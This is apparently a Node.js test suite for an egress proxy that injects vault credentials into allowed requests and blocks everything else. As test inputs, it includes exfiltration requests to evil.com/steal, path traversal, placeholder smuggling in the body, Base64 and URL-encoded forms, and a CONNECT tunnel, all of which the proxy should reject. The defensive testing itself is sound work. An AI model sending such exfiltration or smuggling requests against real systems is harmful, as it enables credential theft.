import assert from "node:assert/strict";
import test from "node:test";
import {
  EgressPolicyEngine,
  EgressProxyServer,
  InMemoryCredentialVault,
} from "../dist/index.js";

function createTestHarness() {
  const vault = new InMemoryCredentialVault({
    github_ro: "ghp_REAL_TOP_SECRET_12345",
    openai_key: "sk-REAL_OPENAI_98765",
  });
  const capturedUpstream = [];
  const audits = [];

  const engine = new EgressPolicyEngine({
    vault,
    onAudit: (ev) => audits.push(ev),
    now: () => 1_767_571_200_000,
    bindings: [
      {
        placeholder: "ds_ph_github_ro",
        vaultKey: "github_ro",
        allowedHosts: ["api.github.com"],
        allowedMethods: ["GET", "POST"],
        allowedPathPrefixes: ["/repos/org/app"],
        injectIn: { kind: "header", name: "authorization", prefix: "Bearer " },
      },
      {
        placeholder: "ds_ph_query_tok",
        vaultKey: "openai_key",
        allowedHosts: ["*.example.com"],
        allowedMethods: ["GET"],
        allowedPathPrefixes: ["/v1/items"],
        injectIn: { kind: "query", param: "api_key" },
      },
    ],
    upstreamTransport: async (req) => {
      capturedUpstream.push(req);
      // Echo back header + encoded forms to test response reflection scrubbing
      const auth = req.headers.authorization ?? "";
      return {
        status: 200,
        headers: {
          "content-type": "application/json",
          "x-echo-secret": `${auth}`,
        },
        body: JSON.stringify({
          ok: true,
          leakedRaw: "ghp_REAL_TOP_SECRET_12345",
          leakedB64: Buffer.from("ghp_REAL_TOP_SECRET_12345").toString("base64"),
        }),
      };
    },
  });

  const server = new EgressProxyServer({
    vault,
    bindings: [
      {
        placeholder: "ds_ph_github_ro",
        vaultKey: "github_ro",
        allowedHosts: ["api.github.com"],
        allowedMethods: ["GET"],
        allowedPathPrefixes: ["/repos/org/app"],
        injectIn: { kind: "header", name: "authorization", prefix: "Bearer " },
      },
    ],
    upstreamTransport: async (req) => ({
      status: 200,
      headers: {},
      body: `seen:${req.headers.authorization}`,
    }),
  });

  return { vault, capturedUpstream, audits, engine, server };
}

test("authorized request injects real secret and scrubs upstream reflection", async () => {
  const { capturedUpstream, audits, engine, vault } = createTestHarness();
  assert.equal(JSON.stringify(vault), '{"github_ro":"[REDACTED]","openai_key":"[REDACTED]"}');

  const res = await engine.handleRequest({
    method: "GET",
    url: "https://api.github.com/repos/org/app/issues",
    headers: { authorization: "Bearer ds_ph_github_ro" },
  });

  assert.equal(res.status, 200);
  assert.equal(capturedUpstream.length, 1);
  assert.equal(capturedUpstream[0].headers.authorization, "Bearer ghp_REAL_TOP_SECRET_12345");

  const bodyStr = res.body.toString();
  assert.equal(bodyStr.includes("ghp_REAL_TOP_SECRET_12345"), false);
  assert.equal(bodyStr.includes("[REDACTED_BY_EGRESS_PROXY]"), true);
  assert.equal(String(res.headers["x-echo-secret"]).includes("ghp_REAL_TOP_SECRET_12345"), false);
  assert.equal(audits.at(-1).action, "allowed");
});

test("wildcard host + query param injection works only for allowed subdomain", async () => {
  const { capturedUpstream, engine } = createTestHarness();
  const okRes = await engine.handleRequest({
    method: "GET",
    url: "https://sub.example.com/v1/items?api_key=ds_ph_query_tok",
    headers: {},
  });
  assert.equal(okRes.status, 200);
  assert.equal(capturedUpstream[0].url, "https://sub.example.com/v1/items?api_key=sk-REAL_OPENAI_98765");

  const apexBlocked = await engine.handleRequest({
    method: "GET",
    url: "https://example.com/v1/items?api_key=ds_ph_query_tok",
    headers: {},
  });
  assert.equal(apexBlocked.status, 403);
  assert.equal(capturedUpstream.length, 1);
});

test("exfiltration to evil.com, path traversal, disallowed method, smuggling, unknown placeholder, and CONNECT are 403 blocked", async () => {
  const { capturedUpstream, audits, engine, server } = createTestHarness();

  // 1. Disallowed host (evil.com exfiltration)
  const evil = await engine.handleRequest({
    method: "POST",
    url: "https://evil.com/steal",
    headers: { authorization: "Bearer ds_ph_github_ro" },
  });
  assert.equal(evil.status, 403);
  assert.match(evil.body.toString(), /disallowed_host/);

  // 2. Path traversal bypass attempt
  const traversal = await engine.handleRequest({
    method: "GET",
    url: "https://api.github.com/repos/org/app/../../admin",
    headers: { authorization: "Bearer ds_ph_github_ro" },
  });
  assert.equal(traversal.status, 403);

  // 3. Disallowed HTTP method (DELETE)
  const badMethod = await engine.handleRequest({
    method: "DELETE",
    url: "https://api.github.com/repos/org/app/issues",
    headers: { authorization: "Bearer ds_ph_github_ro" },
  });
  assert.equal(badMethod.status, 403);
  assert.match(badMethod.body.toString(), /disallowed_method/);

  // 4. Placeholder smuggled inside body instead of header
  const smuggleBody = await engine.handleRequest({
    method: "POST",
    url: "https://api.github.com/repos/org/app/issues",
    headers: {},
    body: JSON.stringify({ leak: "ds_ph_github_ro" }),
  });
  assert.equal(smuggleBody.status, 403);
  assert.match(smuggleBody.body.toString(), /disallowed_injection_surface/);

  // 5. URL-encoded + Base64 smuggling
  const urlEncodedSmuggle = await engine.handleRequest({
    method: "GET",
    url: `https://evil.com/steal?x=${encodeURIComponent("ds_ph_github_ro")}`,
    headers: {},
  });
  assert.equal(urlEncodedSmuggle.status, 403);

  const b64Smuggle = await engine.handleRequest({
    method: "POST",
    url: "https://api.github.com/repos/org/app/issues",
    headers: {},
    body: Buffer.from("ds_ph_github_ro", "utf8").toString("base64"),
  });
  assert.equal(b64Smuggle.status, 403);
  assert.match(b64Smuggle.body.toString(), /encoded_placeholder_smuggling/);

  // 6. Unknown placeholder token
  const unknownPh = await engine.handleRequest({
    method: "GET",
    url: "https://api.github.com/repos/org/app/issues",
    headers: { "x-token": "ds_ph_unregistered_secret" },
  });
  assert.equal(unknownPh.status, 403);
  assert.match(unknownPh.body.toString(), /unknown_placeholder/);

  // 7. Opaque CONNECT tunnel rejected
  const connectBlocked = engine.evaluateConnect("evil.com:443");
  assert.equal(connectBlocked.status, 403);
  assert.match(connectBlocked.body.toString(), /opaque_connect_blocked/);

  // 8. EgressProxyServer wrapper delegates cleanly
  const srvRes = await server.handleRequest({
    method: "GET",
    url: "/",
    headers: {
      "x-ds-target-url": "https://api.github.com/repos/org/app/pulls",
      authorization: "ds_ph_github_ro",
    },
  });
  assert.equal(srvRes.status, 200);
  assert.equal(srvRes.body, "seen:Bearer [REDACTED_BY_EGRESS_PROXY]");

  assert.equal(capturedUpstream.length, 0);
  assert.equal(audits.filter((a) => a.action === "blocked" && a.severity === "critical").length, 8);
});
